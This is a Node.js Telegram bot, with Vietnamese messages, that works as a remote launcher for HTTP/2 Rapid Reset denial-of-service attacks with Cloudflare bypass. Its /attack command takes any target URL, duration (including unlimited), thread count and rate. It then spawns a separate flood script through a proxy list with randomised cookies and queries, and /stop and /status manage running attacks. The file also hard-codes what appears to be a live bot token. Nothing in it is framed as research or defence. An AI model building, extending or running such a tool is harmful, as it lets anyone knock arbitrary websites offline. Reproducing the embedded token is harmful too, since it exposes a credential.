'use strict';

const express = require('express');
const TelegramBot = require('node-telegram-bot-api');
const { spawn } = require('child_process');
const path = require('path');
const fs = require('fs');

const TOKEN = '8655794471:AAEtc2CEKGQrF-XmKzpZEFDP52dH_OE63To';
const PORT = process.env.PORT || 3000;

const app = express();

app.get('/', (req, res) => {
    res.send('xin chào');
});

app.listen(PORT, () => {
    console.log('Web server running on port ' + PORT);
});

const bot = new TelegramBot(TOKEN, { polling: true });

const activeAttacks = new Map();

bot.onText(/\/start/, (msg) => {
    const chatId = msg.chat.id;
    bot.sendMessage(chatId,
        '🔥 *JS2O3 BOT - HTTP/2 RAPID RESET TOOL*\n\n' +
        'Bot tấn công HTTP/2 với bypass Cloudflare\n' +
        'Proxy tự động tải từ proxy.txt\n\n' +
        'Gõ /help để xem danh sách lệnh',
        { parse_mode: 'Markdown' }
    );
});

bot.onText(/\/help/, (msg) => {
    const chatId = msg.chat.id;
    bot.sendMessage(chatId,
        '📋 *DANH SÁCH LỆNH*\n\n' +
        '`/attack <url> <time> <threads> <rate>`\n' +
        'Ví dụ: `/attack https://target.com 60 4 100`\n\n' +
        '`/stop` - Dừng tấn công đang chạy\n' +
        '`/status` - Kiểm tra trạng thái tấn công\n' +
        '`/help` - Hiển thị trợ giúp\n\n' +
        '📌 *Tham số:*\n' +
        '• `url` - URL mục tiêu (https://...)\n' +
        '• `time` - Thời gian giây (hoặc `all` không giới hạn)\n' +
        '• `threads` - Số luồng (1-256)\n' +
        '• `rate` - Tốc độ RPS (1-1000)\n\n' +
        '⚙️ *Chế độ mặc định (tự động):*\n' +
        '• HTTP/2 Rapid Reset\n' +
        '• Cloudflare Bypass\n' +
        '• Cookie random\n' +
        '• Query bypass CF_CHK\n' +
        '• Winter mode ON\n' +
        '• Proxy tự tải từ proxy.txt',
        { parse_mode: 'Markdown' }
    );
});

bot.onText(/\/attack (.+)/, (msg, match) => {
    const chatId = msg.chat.id;
    const args = match[1].trim().split(/\s+/);

    if (args.length < 4) {
        return bot.sendMessage(chatId,
            '❌ Thiếu tham số!\n' +
            'Cú pháp: `/attack <url> <time> <threads> <rate>`\n' +
            'Ví dụ: `/attack https://target.com 60 4 100`',
            { parse_mode: 'Markdown' }
        );
    }

    const [url, time, threads, rate] = args;

    if (!url.startsWith('http://') && !url.startsWith('https://')) {
        return bot.sendMessage(chatId, '❌ URL phải bắt đầu bằng http:// hoặc https://');
    }

    const isUnlimited = time.toLowerCase() === 'all';
    const timeVal = isUnlimited ? '999999' : time;
    const threadsVal = parseInt(threads);
    const rateVal = parseInt(rate);

    if (!isUnlimited && (isNaN(parseInt(timeVal)) || parseInt(timeVal) <= 0)) {
        return bot.sendMessage(chatId, '❌ Thời gian không hợp lệ (nhập số giây hoặc "all")');
    }

    if (isNaN(threadsVal) || threadsVal <= 0 || threadsVal > 256) {
        return bot.sendMessage(chatId, '❌ Số luồng phải từ 1-256');
    }

    if (isNaN(rateVal) || rateVal <= 0 || rateVal > 1000) {
        return bot.sendMessage(chatId, '❌ Tốc độ phải từ 1-1000');
    }

    if (activeAttacks.has(chatId)) {
        return bot.sendMessage(chatId, '⚠️ Đang có tấn công chạy. Gõ /stop để dừng trước.');
    }

    const proxyFile = path.join(__dirname, 'proxy.txt');
    if (!fs.existsSync(proxyFile)) {
        return bot.sendMessage(chatId, '❌ Không tìm thấy file proxy.txt');
    }

    bot.sendMessage(chatId,
        '🚀 *BẮT ĐẦU TẤN CÔNG*\n\n' +
        '🎯 URL: `' + url + '`\n' +
        '⏱ Thời gian: ' + (isUnlimited ? 'Không giới hạn' : timeVal + ' giây') + '\n' +
        '🔀 Luồng: ' + threadsVal + '\n' +
        '⚡ Tốc độ: ' + rateVal + ' RPS\n' +
        '🔒 Mode: HTTP/2 Rapid Reset + CF Bypass\n\n' +
        '✅ Đang tấn công...',
        { parse_mode: 'Markdown' }
    );

    const proc = spawn('node', [
        path.join(__dirname, 'k.js'),
        'GET',
        url,
        timeVal,
        threadsVal.toString(),
        rateVal.toString(),
        proxyFile,
        '--winter',
        '--query', '1',
        '--cookie', '%RAND%',
        '--http', '2',
        '--full',
        '--debug',
        '--randrate',
        '--skip-input'
    ], {
        cwd: __dirname,
        stdio: ['ignore', 'pipe', 'pipe']
    });

    activeAttacks.set(chatId, {
        process: proc,
        url: url,
        time: timeVal,
        threads: threadsVal,
        rate: rateVal,
        startTime: Date.now(),
        isUnlimited: isUnlimited
    });

    proc.on('exit', () => {
        if (activeAttacks.has(chatId)) {
            activeAttacks.delete(chatId);
            bot.sendMessage(chatId, '✅ Tấn công đã hoàn thành!').catch(() => {});
        }
    });

    proc.on('error', (err) => {
        if (activeAttacks.has(chatId)) {
            activeAttacks.delete(chatId);
        }
        bot.sendMessage(chatId, '❌ Lỗi tiến trình: ' + err.message).catch(() => {});
    });

    if (!isUnlimited) {
        setTimeout(() => {
            if (activeAttacks.has(chatId)) {
                const attack = activeAttacks.get(chatId);
                try { attack.process.kill('SIGTERM'); } catch (e) {}
                setTimeout(() => {
                    try { attack.process.kill('SIGKILL'); } catch (e) {}
                }, 3000);
                activeAttacks.delete(chatId);
            }
        }, (parseInt(timeVal) + 10) * 1000);
    }
});

bot.onText(/\/stop/, (msg) => {
    const chatId = msg.chat.id;

    if (!activeAttacks.has(chatId)) {
        return bot.sendMessage(chatId, '⚠️ Không có tấn công nào đang chạy.');
    }

    const attack = activeAttacks.get(chatId);
    try {
        attack.process.kill('SIGTERM');
        setTimeout(() => {
            try { attack.process.kill('SIGKILL'); } catch (e) {}
        }, 3000);
    } catch (e) {}

    activeAttacks.delete(chatId);
    bot.sendMessage(chatId, '🛑 Đã dừng tấn công thành công!');
});

bot.onText(/\/status/, (msg) => {
    const chatId = msg.chat.id;

    if (!activeAttacks.has(chatId)) {
        return bot.sendMessage(chatId, '💤 Không có tấn công nào đang chạy.');
    }

    const attack = activeAttacks.get(chatId);
    const elapsed = Math.floor((Date.now() - attack.startTime) / 1000);
    const remaining = attack.isUnlimited
        ? 'Không giới hạn'
        : Math.max(0, parseInt(attack.time) - elapsed) + ' giây';

    bot.sendMessage(chatId,
        '📊 *TRẠNG THÁI TẤN CÔNG*\n\n' +
        '🎯 URL: `' + attack.url + '`\n' +
        '⏱ Đã chạy: ' + elapsed + ' giây\n' +
        '⏳ Còn lại: ' + remaining + '\n' +
        '🔀 Luồng: ' + attack.threads + '\n' +
        '⚡ Tốc độ: ' + attack.rate + ' RPS',
        { parse_mode: 'Markdown' }
    );
});

bot.on('polling_error', (error) => {
    console.error('Polling error:', error.message);
});

process.on('uncaughtException', (e) => {
    console.error('Uncaught exception:', e.message);
});

process.on('unhandledRejection', (e) => {
    if (e && e.message) console.error('Unhandled rejection:', e.message);
});

console.log('Bot Telegram đã khởi động!');
